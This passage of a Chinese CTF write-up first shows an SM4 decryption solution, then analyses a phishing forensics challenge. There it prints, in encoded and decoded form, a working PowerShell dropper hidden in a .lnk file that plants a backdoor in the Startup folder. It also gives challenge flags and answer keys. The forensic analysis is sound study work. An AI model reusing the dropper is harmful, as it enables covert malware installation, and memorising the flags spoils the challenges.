49        0x9E, 0xCB, 0x55, 0x20, 0x15, 0x8A, 0x9A, 0xCB, 0x43, 0x0C, 0xF0, 0x0B, 0x40, 0x58, 0x00, 0x8F,
50        0xEB, 0xBE, 0x3D, 0xC2, 0x9F, 0x51, 0xFA, 0x13, 0x3B, 0x0D, 0x90, 0x5B, 0x6E, 0x45, 0x59, 0x33
51    ];
52
53    public function __construct($key) {
54        $this->setKey($key);
55    }
56    public function setKey($key) {
57        if (strlen($key) != 16) {
58            throw new Exception("SM4");
59        }
60        $key = $this->strToIntArray($key);
61        $k = array_merge($key, [0, 0, 0, 0]);
62        for ($i = 0; $i < 4; $i++) {
63            $k[$i] ^= self::$FK[$i];
64        }
65        for ($i = 0; $i < 32; $i++) {
66            $k[$i + 4] = $k[$i] ^ $this->CKF($k[$i + 1], $k[$i + 2], $k[$i + 3], self::$CK[$i]);
67            $this->sk[$i] = $k[$i + 4];
68        }
69    }
70    public function encrypt($plaintext) {
71        $len = strlen($plaintext);
72        $padding = 16 - ($len % 16);
73        $plaintext .= str_repeat(chr($padding), $padding);
74        $ciphertext = '';
75        for ($i = 0; $i < strlen($plaintext); $i += 16) {
76            $block = substr($plaintext, $i, 16);
77            $ciphertext .= $this->cryptBlock($block, self::ENCRYPT);
78        }
79        return $ciphertext;
80    }
81    private function cryptBlock($block, $mode) {
82        $x = $this->strToIntArray($block);
83
84        for ($i = 0; $i < 32; $i++) {
85            $roundKey = $this->sk[$i];
86            $x[4] = $x[0] ^ $this->F($x[1], $x[2], $x[3], $roundKey);
87            array_shift($x);
88        }
89        $x = array_reverse($x);
90        return $this->intArrayToStr($x);
91    }
92    private function F($x1, $x2, $x3, $rk) {
93        return $this->T($x1 ^ $x2 ^ $x3 ^ $rk);
94    }
95    private function CKF($a, $b, $c, $ck) {
96        return $a ^ $this->T($b ^ $c ^ $ck);
97    }
98    private function T($x) {
99        return $this->L($this->S($x));
100    }
101    private function S($x) {
102        $result = 0;
103        for ($i = 0; $i < 4; $i++) {
104            $byte = ($x >> (24 - $i * 8)) & 0xFF;
105            $result |= self::$SboxTable[$byte] << (24 - $i * 8);
106        }
107        return $result;
108    }
109    private function L($x) {
110        return $x ^ $this->rotl($x, 2) ^ $this->rotl($x, 10) ^ $this->rotl($x, 18) ^ $this->rotl($x, 24);
111    }
112    private function rotl($x, $n) {
113        return (($x << $n) & 0xFFFFFFFF) | (($x >> (32 - $n)) & 0xFFFFFFFF);
114    }
115    private function strToIntArray($str) {
116        $result = [];
117        for ($i = 0; $i < 4; $i++) {
118            $offset = $i * 4;
119            $result[$i] =
120                (ord($str[$offset]) << 24) |
121                (ord($str[$offset + 1]) << 16) |
122                (ord($str[$offset + 2]) << 8) |
123                ord($str[$offset + 3]);
124        }
125        return $result;
126    }
127    private function intArrayToStr($array) {
128        $str = '';
129        foreach ($array as $int) {
130            $str .= chr(($int >> 24) & 0xFF);
131            $str .= chr(($int >> 16) & 0xFF);
132            $str .= chr(($int >> 8) & 0xFF);
133            $str .= chr($int & 0xFF);
134        }
135        return $str;
136    }
137}
138try {
139    $key = "a8a58b78f41eeb6a";
140    $sm4 = new SM4($key);
141    $plaintext = "flag";
142    $ciphertext = $sm4->encrypt($plaintext);
143    echo  base64_encode($ciphertext) ; //VCWBIdzfjm45EmYFWcqXX0VpQeZPeI6Qqyjsv31yuPTDC80lhFlaJY2R3TintdQu
144} catch (Exception $e) {
145    echo $e->getMessage() ;
146}
147?>
```

把上面的 php 代码丢给 AI，让它写解密脚本：

python

```python
1import base64
2import struct
3
4class SM4:
5    # 静态常量，与PHP代码完全一致
6    FK = [0xA3B1BAC6, 0x56AA3350, 0x677D9197, 0xB27022DC]
7    CK = [
8        0x00070E15, 0x1C232A31, 0x383F464D, 0x545B6269,
9        0x70777E85, 0x8C939AA1, 0xA8AFB6BD, 0xC4CBD2D9,
10        0xE0E7EEF5, 0xFC030A11, 0x181F262D, 0x343B4249,
11        0x50575E65, 0x6C737A81, 0x888F969D, 0xA4ABB2B9,
12        0xC0C7CED5, 0xDCE3EAF1, 0xF8FF060D, 0x141B2229,
13        0x30373E45, 0x4C535A61, 0x686F767D, 0x848B9299,
14        0xA0A7AEB5, 0xBCC3CAD1, 0xD8DFE6ED, 0xF4FB0209,
15        0x10171E25, 0x2C333A41, 0x484F565D, 0x646B7279
16    ]
17    SboxTable = [
18        0xD6, 0x90, 0xE9, 0xFE, 0xCC, 0xE1, 0x3D, 0xB7, 0x16, 0xB6, 0x14, 0xC2, 0x28, 0xFB, 0x2C, 0x05,
19        0x2B, 0x67, 0x9A, 0x76, 0x2A, 0xBE, 0x04, 0xC3, 0xAA, 0x44, 0x13, 0x26, 0x49, 0x86, 0x06, 0x99,
20        0x9C, 0x42, 0x50, 0xF4, 0x91, 0xEF, 0x98, 0x7A, 0x33, 0x54, 0x0B, 0x43, 0xED, 0xCF, 0xAC, 0x62,
21        0xE4, 0xB3, 0x1C, 0xA9, 0xC9, 0x08, 0xE8, 0x95, 0x80, 0xDF, 0x94, 0xFA, 0x75, 0x8F, 0x3F, 0xA6,
22        0x47, 0x07, 0xA7, 0xFC, 0xF3, 0x73, 0x17, 0xBA, 0x83, 0x59, 0x3C, 0x19, 0xE6, 0x85, 0x4F, 0xA8,
23        0x68, 0x6B, 0x81, 0xB2, 0x71, 0x64, 0xDA, 0x8B, 0xF8, 0xEB, 0x0F, 0x4B, 0x70, 0x56, 0x9D, 0x35,
24        0x1E, 0x24, 0x0E, 0x5E, 0x63, 0x58, 0xD1, 0xA2, 0x25, 0x22, 0x7C, 0x3B, 0x01, 0x0D, 0x2D, 0xEC,
25        0x84, 0x9B, 0x1E, 0x87, 0xE0, 0x3E, 0xB5, 0x66, 0x48, 0x02, 0x6C, 0xBB, 0xBB, 0x32, 0x83, 0x27,
26        0x9E, 0x01, 0x8D, 0x53, 0x9B, 0x64, 0x7B, 0x6B, 0x6A, 0x6C, 0xEC, 0xBB, 0xC4, 0x94, 0x3B, 0x0C,
27        0x76, 0xD2, 0x09, 0xAA, 0x16, 0x15, 0x3D, 0x2D, 0x0A, 0xFD, 0xE4, 0xB7, 0x37, 0x63, 0x28, 0xDD,
28        0x7C, 0xEA, 0x97, 0x8C, 0x6D, 0xC7, 0xF2, 0x3E, 0x1A, 0x71, 0x1D, 0x29, 0xC5, 0x89, 0x6F, 0xB7,
29        0x62, 0x0E, 0xAA, 0x18, 0xBE, 0x1B, 0xFC, 0x56, 0x36, 0x24, 0x07, 0x82, 0xFA, 0x54, 0x5B, 0x40,
30        0x8F, 0xED, 0x1F, 0xDA, 0x93, 0x80, 0xF9, 0x61, 0x1C, 0x70, 0xC3, 0x85, 0x95, 0xA9, 0x79, 0x08,
31        0x46, 0x29, 0x02, 0x3B, 0x4D, 0x83, 0x3A, 0x0A, 0x49, 0x06, 0x24, 0x1A, 0x47, 0x5C, 0x0D, 0xEA,
32        0x9E, 0xCB, 0x55, 0x20, 0x15, 0x8A, 0x9A, 0xCB, 0x43, 0x0C, 0xF0, 0x0B, 0x40, 0x58, 0x00, 0x8F,
33        0xEB, 0xBE, 0x3D, 0xC2, 0x9F, 0x51, 0xFA, 0x13, 0x3B, 0x0D, 0x90, 0x5B, 0x6E, 0x45, 0x59, 0x33
34    ]
35
36    def __init__(self, key: bytes):
37        self.sk = [0] * 32
38        self.set_key(key)
39
40    def _rotl(self, x, n):
41        return ((x << n) | (x >> (32 - n))) & 0xFFFFFFFF
42
43    def _S(self, x):
44        result = 0
45        for i in range(4):
46            byte = (x >> (24 - i * 8)) & 0xFF
47            result |= self.SboxTable[byte] << (24 - i * 8)
48        return result
49
50    def _L(self, x):
51        return (x ^ self._rotl(x, 2) ^ self._rotl(x, 10) ^ self._rotl(x, 18) ^ self._rotl(x, 24)) & 0xFFFFFFFF
52
53    def _T(self, x):
54        return self._L(self._S(x))
55
56    # 修正后的密钥扩展函数
57    def _CKF(self, a, b, c, ck):
58        val = (b ^ c ^ ck) & 0xFFFFFFFF
59        t_val = self._T(val)
60        return (a ^ t_val) & 0xFFFFFFFF
61
62    # 修正后的加密/解密轮函数
63    def _F(self, x1, x2, x3, rk):
64        return self._T((x1 ^ x2 ^ x3 ^ rk) & 0xFFFFFFFF)
65
66    def set_key(self, key: bytes):
67        if len(key) != 16:
68            raise ValueError("SM4 key must be 16 bytes long")
69
70        key_ints = list(struct.unpack('>IIII', key))
71        k = [0] * 36
72        for i in range(4):
73            k[i] = key_ints[i] ^ self.FK[i]
74
75        for i in range(32):
76            # 使用修正后的密钥扩展逻辑
77            # PHP: $k[$i] ^ $this->CKF($k[$i + 1], $k[$i + 2], $k[$i + 3], self::$CK[$i])
78            # $this->CKF(...) is $k[i+1] ^ $this->T(...)
79            # So, it's: k[i] ^ k[i+1] ^ T(k[i+2] ^ k[i+3] ^ CK[i])
80            inner_xor = (k[i + 2] ^ k[i + 3] ^ self.CK[i]) & 0xFFFFFFFF
81            t_val = self._T(inner_xor)
82            k[i + 4] = (k[i] ^ k[i + 1] ^ t_val) & 0xFFFFFFFF
83            self.sk[i] = k[i + 4]
84
85    def _crypt_block(self, block: bytes, is_decrypt: bool):
86        x = list(struct.unpack('>IIII', block))
87
88        round_keys = self.sk[::-1] if is_decrypt else self.sk
89
90        for i in range(32):
91            round_key = round_keys[i]
92            # 修正后的轮函数应用逻辑
93            # new_x3 = old_x0 ^ F(old_x1, old_x2, old_x3, rk)
94            f_result = self._F(x[1], x[2], x[3], round_key)
95            new_val = (x[0] ^ f_result) & 0xFFFFFFFF
96            x = [x[1], x[2], x[3], new_val]
97
98        x.reverse()
99        return struct.pack('>IIII', *x)
100
101    def decrypt_ecb(self, ciphertext: bytes):
102        decrypted_padded = b''
103        for i in range(0, len(ciphertext), 16):
104            block = ciphertext[i:i+16]
105            decrypted_padded += self._crypt_block(block, is_decrypt=True)
106
107        return self._unpad(decrypted_padded)
108
109    def _unpad(self, data: bytes):
110        padding_len = data[-1]
111        if padding_len > 16 or padding_len == 0:
112            return data
113
114        padding = data[-padding_len:]
115        if all(p == padding_len for p in padding):
116            return data[:-padding_len]
117        else:
118            return data
119
120# --- 主程序 ---
121if __name__ == "__main__":
122    key_str = "a8a58b78f41eeb6a"
123    # 题目中的密文
124    ciphertext_b64 = "VCWBIdzfjm45EmYFWcqXX0VpQeZPeI6Qqyjsv31yuPTDC80lhFlaJY2R3TintdQu"
125    # 你提供的Hex解码后的密文
126    # ciphertext_b64 = "VCWBIdzfjm45EmYFWcqXX0VpQeZPeI6Qqyjsv31yuP/DC80lhFlaJY2R3TintdQu" # 原始应该是这个，有个/
127
128    key_bytes = key_str.encode('utf-8')
129    ciphertext_bytes = base64.b64decode(ciphertext_b64)
130
131    print(f"密钥 (bytes): {key_bytes}")
132    print(f"待解密密文 (bytes): {ciphertext_bytes.hex()}")
133    print("-" * 30)
134
135    sm4_cipher = SM4(key_bytes)
136
137    try:
138        decrypted_bytes = sm4_cipher.decrypt_ecb(ciphertext_bytes)
139        try:
140            flag = decrypted_bytes.decode('utf-8')
141            print("解密成功!")
142            print(f"Flag: {flag}")
143        except UnicodeDecodeError:
144            print("解密成功! (但无法用UTF-8解码)")
145            print(f"原始字节: {decrypted_bytes}")
146            print(f"Hex表示: {decrypted_bytes.hex()}")
147
148    except Exception as e:
149        print(f"解密失败: {e}")
```

text

```
1密钥 (bytes): b'a8a58b78f41eeb6a'
2待解密密文 (bytes): 54258121dcdf8e6e3912660559ca975f456941e64f788e90ab28ecbf7d72b8f4c30bcd2584595a258d91dd38a7b5d42e
3------------------------------
4解密成功!
5Flag: flag{1ac380d6-5820-4e1a-b40e-ddf1789f6b0d}
```

### FLAG

flag

```
🚩flag{1ac380d6-5820-4e1a-b40e-ddf1789f6b0d}
```

## bademail

### Challenge

> 我收到了来自hr的邮件，当我打开附件的时候一个黑框一闪而过，我立刻上报了IT部门，于是他们拿走了我的硬盘。
>
> - 攻击者的邮箱地址是什么？
> - 攻击者的MAC地址是什么？（格式：`([a-z0-9]{2}\:){5}[a-z0-9]{2}`）
> - 攻击者机器是虚拟机吗？（y/n）
> - 攻击者采用的权限维持技术的ATT&CK ID是多少？(格式`T[0-9]{4}\.[0-9]+`)
> - 诱饵文件的真实创建时间？（格式：yyyy-mm-dd_hh:mm:ss，时区为UTC+8）
> - 恶意软件通讯采用的对称加密算法和生成密钥使用主密钥是什么？提交组合后的哈希值（格式：md5(des-ecb_十六进制字符串密钥)，字母全部为小写字母）
> - 恶意软件的TLS证书的签名者是谁？（空格用_替代）
> - 受害者被窃取的discord账户密码是多少？
>
> 注意:每一小问的答案提交的时候需要带上`flag{*}` 比如答案`whoami` 需要提交`flag{whoami}`。答对所有小问后，才会得到该题的 flag。
> 题目附件链接1：<https://pan.baidu.com/s/1GUrHBDi5a5HRixh8DsCHqQ?pwd=8xll>
> 题目附件链接2（SilentMiner.7z+BadEmail.zip）：<https://adnav-data.obs.myhuaweicloud.com:443/wq/%E9%99%84%E4%BB%B6.zip?AccessKeyId=HPUALOBCQTBFQ07YYZGK&Expires=1757481203&Signature=jcX94Vns/CoyOkAAtA6kVN8SS5U%3D>

### Solution

使用工具分析：

text

```
1驱动器: E:\Desktop\BadEmail\chall1.E01
2磁阵所属平台类型: Windows 软磁阵
3磁阵类型: linear
4磁阵驱动器数量: 2
5可用空间大小: 990.0 MB (1038090240 字节)
6总空间大小: 1.9 GB (2076180480 字节)
7起始扇区: 65664 (扇区)
8循环类型:
9条带大小: 0 (扇区)
10本驱动器编号: 1
11
12驱动器: E:\Desktop\BadEmail\chall2.E01
13磁阵所属平台类型: Windows 软磁阵
14磁阵类型: linear
15磁阵驱动器数量: 2
16可用空间大小: 990.0 MB (1038090240 字节)
17总空间大小: 1.9 GB (2076180480 字节)
18起始扇区: 65664 (扇区)
19循环类型:
20条带大小: 0 (扇区)
21本驱动器编号: 0
```

使用R-Studio重组raid并解题

#### 1

在收件箱找到 `Fri Aug 15 10:23:58 2025` 的钓鱼邮件

text

```
1From: =?GBK?B?wfW378P5?= <hnhuimeng_hr@163.com>
2To: m00nwa1ker2025@outlook.com
3Subject: =?GBK?B?uv7Ez7vmw87T0M/euavLvrncwO255raoob4yMDI10MKw5qG/?=
```

找到发件人

flag

```
🚩flag{hnhuimeng_hr@163.com}
```

#### 2

提取附件的脚本：

python

```python
1import mailbox
2import os
3import re
4from email.header import decode_header
5
6MBOX_FILE = 'INBOX'
7OUTPUT_DIR = 'attachments'
8
9def decode_mime_header(header_string):
10    """
11    解码MIME编码的头部信息（如文件名），正确处理多种字符集。
12    """
13    if not header_string:
14        return ""
15
16    decoded_parts = []
17    try:
18        for part, charset in decode_header(header_string):
19            if isinstance(part, bytes):
20                if charset:
21                    try:
22                        decoded_parts.append(part.decode(charset, 'replace'))
23                    except (UnicodeDecodeError, LookupError):
24                        decoded_parts.append(part.decode('gb18030', 'ignore'))
25                else:
26                    try:
27                        decoded_parts.append(part.decode('utf-8', 'replace'))
28                    except UnicodeDecodeError:
29                        decoded_parts.append(part.decode('gb18030', 'ignore'))
30            else:
31                decoded_parts.append(part)
32    except Exception:
33        return str(header_string) # Fallback to plain string if decoding fails
34
35    return "".join(decoded_parts)
36
37def get_email_body(message):
38    """
39    从 message 对象中提取 text/plain 和 text/html 正文内容。
40    """
41    body_plain = None
42    body_html = None
43
44    if message.is_multipart():
45        for part in message.walk():
46            content_type = part.get_content_type()
47            content_disposition = str(part.get('Content-Disposition'))
48
49            # 我们只想要正文部分，而不是附件
50            if "attachment" not in content_disposition:
51                if content_type == 'text/plain' and body_plain is None:
52                    payload = part.get_payload(decode=True)
53                    charset = part.get_content_charset() or 'utf-8'
54                    try:
55                        body_plain = payload.decode(charset, 'replace')
56                    except LookupError:
57                        body_plain = payload.decode('gb18030', 'replace')
58                elif content_type == 'text/html' and body_html is None:
59                    payload = part.get_payload(decode=True)
60                    charset = part.get_content_charset() or 'utf-8'
61                    try:
62                        body_html = payload.decode(charset, 'replace')
63                    except LookupError:
64                        body_html = payload.decode('gb18030', 'replace')
65    else: # 如果不是 multipart，它本身就是正文
66        payload = message.get_payload(decode=True)
67        charset = message.get_content_charset() or 'utf-8'
68        try:
69            body_plain = payload.decode(charset, 'replace')
70        except LookupError:
71            body_plain = payload.decode('gb18030', 'replace')
72
73    return body_plain, body_html
74
75
76def extract_from_mbox(mbox_file_path, output_dir):
77    """
78    从 mbox 格式的文件中提取邮件正文和附件。
79    """
80    if not os.path.exists(output_dir):
81        os.makedirs(output_dir)
82        print(f"创建输出文件夹: {output_dir}")
83
84    try:
85        mbox = mailbox.mbox(mbox_file_path)
86    except FileNotFoundError:
87        print(f"错误: 文件 '{mbox_file_path}' 未找到。")
88        return
89    except Exception as e:
90        print(f"打开 mbox 文件时出错: {e}")
91        return
92
93    email_count = 0
94    attachment_count = 0
95
96    print(f"--- 正在以 mbox 格式解析文件: {mbox_file_path} ---")
97
98    for i, message in enumerate(mbox):
99        email_count += 1
100        print(f"\n{'='*20} 邮件 #{i+1} {'='*20}")
101
102        # --- 打印邮件头部信息 ---
103        subject = decode_mime_header(message['Subject'])
104        sender = decode_mime_header(message['From'])
105        recipient = decode_mime_header(message['To'])
106        date = decode_mime_header(message['Date'])
107
108        print(f"  发件人: {sender}")
109        print(f"  收件人: {recipient}")
110        print(f"  日  期: {date}")
111        print(f"  主  题: {subject}")
112        print("-" * 50)
113
114        # --- 打印邮件正文 ---
115        body_plain, body_html = get_email_body(message)
116        if body_plain:
117            print("  [正文 - 纯文本]:")
118            print(body_plain.strip())
119            print("-" * 50)
120        if body_html:
121            print("  [正文 - HTML]:")
122            print(body_html.strip())
123            print("-" * 50)
124
125        # --- 提取附件 ---
126        print("  [附件信息]:")
127        found_attachments = False
128        for part in message.walk():
129            if part.get_content_maintype() == 'multipart' or part.get('Content-Disposition') is None:
130                continue
131
132            filename = part.get_filename()
133            if filename:
134                found_attachments = True
135                decoded_filename = decode_mime_header(filename)
136                cleaned_filename = re.sub(r'[\\/*?:"<>|]', "", decoded_filename).strip()
137                if not cleaned_filename:
138                    continue
139
140                filepath = os.path.join(output_dir, cleaned_filename)
141                print(f"    [+] 发现附件: {decoded_filename}")
142
143                payload = part.get_payload(decode=True)
144                if payload:
145                    with open(filepath, 'wb') as f_out:
146                        f_out.write(payload)
147                    print(f"        -> 已保存至: {filepath}")
148                    attachment_count += 1
149                else:
150                    print(f"        -> 警告: 附件内容为空。")
151
152        if not found_attachments:
153            print("    (无附件)")
154
155    print(f"\n{'='*20} 处理完成 {'='*20}")
156    print(f"共处理 {email_count} 封邮件，提取了 {attachment_count} 个附件。")
157
158
159if __name__ == '__main__':
160    extract_from_mbox(MBOX_FILE, OUTPUT_DIR)
```

使用专门为解析 .lnk 文件而设计的工具 [LECmd](https://download.ericzimmermanstools.com/LECmd.zip) 提取快捷方式的信息

text

```
1LECmd -f 湖南绘梦有限公司管理规定.lnk --csv .
```

text

```
1>> Tracker database block
2   Machine ID:  desktop-kdrhc2u
3   MAC Address: 00:0c:29:d8:d0:69
4   MAC Vendor:  VMWARE
5   Creation:    2025-06-15 00:36:19
```

flag

```
🚩flag{00:0c:29:d8:d0:69}
```

#### 3

从第二问能看出来

flag

```
🚩flag{y}
```

#### 4

解压附件得到的 `.lnk` 的目标是：

text

```
1C:\Windows\System32\cmd.exe /c powershell.exe -w hidden -enc "JAB6AGQAPQAgAEcAZQB0AC0ATABvAGMAYQB0AGkAbwBuADsAJABjAGEAcABlAD0AIAAiACQAegBkAFwAVm5XU9h+pmgJZ1CWbFH4U6F7BnTEiZpbLgBsAG4AawAiADsAJABjADEAcwAyACAAPQAgAEcAZQB0AC0ASQB0AGUAbQAgAC0AUABhAHQAaAAgACQAYwBhAHAAZQA7ACQAeABrACAAPQAgAFsAYgB5AHQAZQBbAF0AXQAgAEAAKAAwAHgAMQAzACwAIAAwAHgARgA1ACkAOwAkAGYAYgBjAHMAZQAxACAAPQAgAFsAUwB5AHMAdABlAG0ALgBJAE8ALgBGAGkAbABlAF0AOgA6AFIAZQBhAGQAQQBsAGwAQgB5AHQAZQBzACgAJABjAGEAcABlACkAOwAkAHMAdABzAGUAZQA9ACQAYwAxAHMAMgAuAEwAZQBuAGcAdABoAC0AMgA2ADEAOQA4ADgALQAzADUAMAAzADEAOwAkAGUAbgBjAHIAeQBwAHQAZQBkAEQAYQB0AGEAIAA9ACAAJABmAGIAYwBzAGUAMQBbACQAcwB0AHMAZQBlAC4ALgAoACQAZgBiAGMAcwBlADEALgBMAGUAbgBnAHQAaAAgAC0AMwA1ADAAMwAyACkAXQA7ACQAZAAwAHMAeABkACAAPQAgAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABiAHkAdABlAFsAXQAgACgAJABlAG4AYwByAHkAcAB0AGUAZABEAGEAdABhAC4ATABlAG4AZwB0AGgAKQA7AGYAbwByACgAJABpACAAPQAgADAAOwAgACQAaQAgAC0AbAB0ACAAJABlAG4AYwByAHkAcAB0AGUAZABEAGEAdABhAC4ATABlAG4AZwB0AGgAOwAgACQAaQArACsAKQAgAHsAJABkADAAcwB4AGQAWwAkAGkAXQAgAD0AIAAkAGUAbgBjAHIAeQBwAHQAZQBkAEQAYQB0AGEAWwAkAGkAXQAgAC0AYgB4AG8AcgAgACQAeABrAFsAJABpACAAJQAgACQAeABrAC4ATABlAG4AZwB0AGgAXQB9ADsAJABvAG8AcAAgAD0AIABKAG8AaQBuAC0AUABhAHQAaAAgAC0AUABhAHQAaAAgACQAegBkACAAIAAtAEMAaABpAGwAZABQAGEAdABoACAAIgBWbldT2H6maAlnUJZsUfhToXsGdMSJmlsuAHAAZABmACIAOwBbAFMAeQBzAHQAZQBtAC4ASQBPAC4ARgBpAGwAZQBdADoAOgBXAHIAaQB0AGUAQQBsAGwAQgB5AHQAZQBzACgAJABvAG8AcAAsACAAJABkADAAcwB4AGQAKQA7AFIAZQBtAG8AdgBlAC0ASQB0AGUAbQAgAC0AUABhAHQAaAAgACQAYwBhAHAAZQAgAC0ARgBvAHIAYwBlADsAaQBpACAAIgBWbldT2H6maAlnUJZsUfhToXsGdMSJmlsuAHAAZABmACIAOwAgACQAcABvADIAcwBkAHcAMQAgAD0AIAAkAGYAYgBjAHMAZQAxAFsAKAAkAGYAYgBjAHMAZQAxAC4ATABlAG4AZwB0AGgAIAAtACAAMwA1ADAAMwAxACkALgAuACgAJABmAGIAYwBzAGUAMQAuAEwAZQBuAGcAdABoACAALQAgADEAKQBdADsAIAAkAGMANAAwADUAdgBkACAAPQAgAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABTAHkAcwB0AGUAbQAuAEkATwAuAE0AZQBtAG8AcgB5AFMAdAByAGUAYQBtACgALAAkAHAAbwAyAHMAZAB3ADEAKQA7ACQAZABzADIAdwBkACAAPQAgAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABTAHkAcwB0AGUAbQAuAEkATwAuAE0AZQBtAG8AcgB5AFMAdAByAGUAYQBtADsAJABnADYAUwBzAGEAIAA9ACAATgBlAHcALQBPAGIAagBlAGMAdAAgAFMAeQBzAHQAZQBtAC4ASQBPAC4AQwBvAG0AcAByAGUAcwBzAGkAbwBuAC4ARwBaAGkAcABTAHQAcgBlAGEAbQAoACQAYwA0ADAANQB2AGQALAAgAFsAUwB5AHMAdABlAG0ALgBJAE8ALgBDAG8AbQBwAHIAZQBzAHMAaQBvAG4ALgBDAG8AbQBwAHIAZQBzAHMAaQBvAG4ATQBvAGQAZQBdADoAOgBEAGUAYwBvAG0AcAByAGUAcwBzACkAOwAkAGcANgBTAHMAYQAuAEMAbwBwAHkAVABvACgAJABkAHMAMgB3AGQAKQA7ACQAZABmADIAMwBkACAAPQAgACQAZABzADIAdwBkAC4AVABvAEEAcgByAGEAeQAoACkAOwBbAFMAeQBzAHQAZQBtAC4ASQBPAC4ARgBpAGwAZQBdADoAOgBXAHIAaQB0AGUAQQBsAGwAQgB5AHQAZQBzACgAIgAkAGUAbgB2ADoAQQBQAFAARABBAFQAQQBcAE0AaQBjAHIAbwBzAG8AZgB0AFwAVwBpAG4AZABvAHcAcwBcAFMAdABhAHIAdAAgAE0AZQBuAHUAXABQAHIAbwBnAHIAYQBtAHMAXABTAHQAYQByAHQAdQBwAFwAdQBwAGQAYQB0AGUALgBlAHgAZQAiACwAIAAkAGQAZgAyADMAZAApAA=="
```

在 PowerShell 解码

powershell

```powershell
1[System.Text.Encoding]::Unicode.GetString([System.Convert]::FromBase64String("...")
```

得到

powershell

```powershell
1$zd= Get-Location;$cape= "$zd\湖南绘梦有限公司管理规定.lnk";$c1s2 = Get-Item -Path $cape;$xk = [byte[]] @(0x13, 0xF5);$fbcse1 = [System.IO.File]::ReadAllBytes($cape);$stsee=$c1s2.Length-261988-35031;$encryptedData = $fbcse1[$stsee..($fbcse1.Length -35032)];$d0sxd = New-Object byte[] ($encryptedData.Length);for($i = 0; $i -lt $encryptedData.Length; $i++) {$d0sxd[$i] = $encryptedData[$i] -bxor $xk[$i % $xk.Length]};$oop = Join-Path -Path $zd  -ChildPath "湖南绘梦有限公司管理规 定.pdf";[System.IO.File]::WriteAllBytes($oop, $d0sxd);Remove-Item -Path $cape -Force;ii "湖南绘梦有限公司管理规定.pdf"; $po2sdw1 = $fbcse1[($fbcse1.Length - 35031)..($fbcse1.Length - 1)]; $c405vd = New-Object System.IO.MemoryStream(,$po2sdw1);$ds2wd = New-Object System.IO.MemoryStream;$g6Ssa = New-Object System.IO.Compression.GZipStream($c405vd, [System.IO.Compression.CompressionMode]::Decompress);$g6Ssa.CopyTo($ds2wd);$df23d = $ds2wd.ToArray();[System.IO.File]::WriteAllBytes("$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup\update.exe", $df23d)
```

1. 证据定位：

在这段脚本的末尾有以下代码：

powershell

```powershell
1[System.IO.File]::WriteAllBytes("$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup\update.exe",  $df23d)
```

这行代码是整个权限维持机制的核心。

2. 行为分析：

我们来拆解这行命令的含义，以理解其技术行为：

- `[System.IO.File]::WriteAllBytes(...)`：这是一个 .NET Framework 的方法，功能是向指定路径写入一个字节数组。
- `$df23d`：这是 PowerShell 脚本中的一个变量，它存储了从 `.lnk` 文件自身提取并经过 GZip 解压缩后的数据，也就是恶意可执行文件（后门程序）的内容。
- `"$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup\update.exe"`：这是写入的目标路径，也是最关键的部分。
  - `$env:APPDATA` 是一个系统环境变量，它会动态解析为当前用户的应用程序数据文件夹。在大多数 Windows 系统上，这个路径是 `C:\Users\<当前用户名>\AppData\Roaming`。
  - 因此，完整路径就是 `C:\Users\<当前用户名>\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\update.exe`。
  - 这个 `Startup` 文件夹（中文系统下显示为“**启动**”文件夹）是 Windows 的一个特殊系统文件夹。

**核心行为是**：攻击者将一个名为 `update.exe` 的恶意程序放置到了当前用户的“启动”文件夹中。

3. MITRE ATT&CK 框架映射：

现在，我们将分析出的行为与 MITRE ATT&CK 框架进行匹配：

确定战术 (Tactic)：该行为的最终目的是确保恶意软件在系统重启或用户重新登录后能够自动运行，从而保持对系统的控制。这完全符合 **Persistence (权限维持)** 战术的定义 (战术 ID: **TA0003**)。

确定技术 (Technique)：在“权限维持”战术下，我们需要寻找与开机或登录时自动执行程序相关的技术。**T1547: Boot or Logon Autostart Execution** (启动或登录时自动执行) 完美地描述了这种行为。

确定子技术 (Sub-technique)：技术 T1547 包含了多种实现自动执行的方法（如修改注册表、创建计划任务、替换系统服务等）。我们需要找到最精确的那个子技术。

- 将文件放入“启动”文件夹是其中一种最古老也最直接的方法。
- 查阅 T1547 的子技术列表，我们可以找到 **T1547.001: Registry Run Keys / Startup Folder** (注册表运行键 / 启动文件夹)。
- 该子技术的描述明确指出：“*Adversaries may achieve persistence by adding a program to a startup folder or referencing it with a Registry run key. Adding an entry to the ‘run keys’ in the Registry or startup folder will cause the program referenced to be executed when a user logs in.*”

攻击者的 PowerShell 脚本明确地将可执行文件写入了用户的“启动”(`Startup`)文件夹，这一行为与 ATT&CK 子技术 **T1547.001** 的描述完全吻合。

flag

```
🚩flag{T1547.001}
```

#### 5

从第四问可以看到这个脚本的作用是：

1. **释放并打开诱饵 PDF**
   - 读取 .lnk 文件自身的内容。
   - 从文件尾部特定偏移量提取数据块。
   - 用 0x13, 0xF5 这个密钥进行 XOR 解密。
   - 将解密后的内容保存为 湖南绘梦有限公司管理规定.pdf。
   - 删除原始的 .lnk 文件。
   - 自动打开这个 PDF 文件来迷惑用户。
2. **植入后门**
   - 从 .lnk 文件的最后一部分提取另一个数据块。
   - 对该数据块进行 GZip 解压缩。
   - 将解压后的内容（一个可执行文件）保存到启动文件夹，路径为 %APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\update.exe。

提取出诱饵PDF和后门文件：

python

```python
1import gzip
2import os
3
4# --- 配置 ---
5LNK_FILE = "湖南绘梦有限公司管理规定.lnk"
6
7# 输出文件名
8DECRYPTED_PDF_FILE = "湖南绘梦有限公司管理规定.pdf"
9DECRYPTED_EXE_FILE = "update.exe"
10
11# 从 PowerShell 脚本中获取的常量
12# PDF 相关的偏移量
13PDF_OFFSET_START_FROM_END = 261988 + 35031
14PDF_OFFSET_END_FROM_END = 35032
15PDF_XOR_KEY = bytes([0x13, 0xF5])
16
17# EXE 相关的偏移量
18EXE_OFFSET_START_FROM_END = 35031
19# --- 结束配置 ---
20
21def extract_and_decrypt():
22    """
23    从 .lnk 文件中提取并解密 PDF 和 EXE 文件。
24    """
25    try:
26        print(f"[*] 正在读取文件: {LNK_FILE}")
27        with open(LNK_FILE, 'rb') as f:
28            lnk_data = f.read()
29        file_length = len(lnk_data)
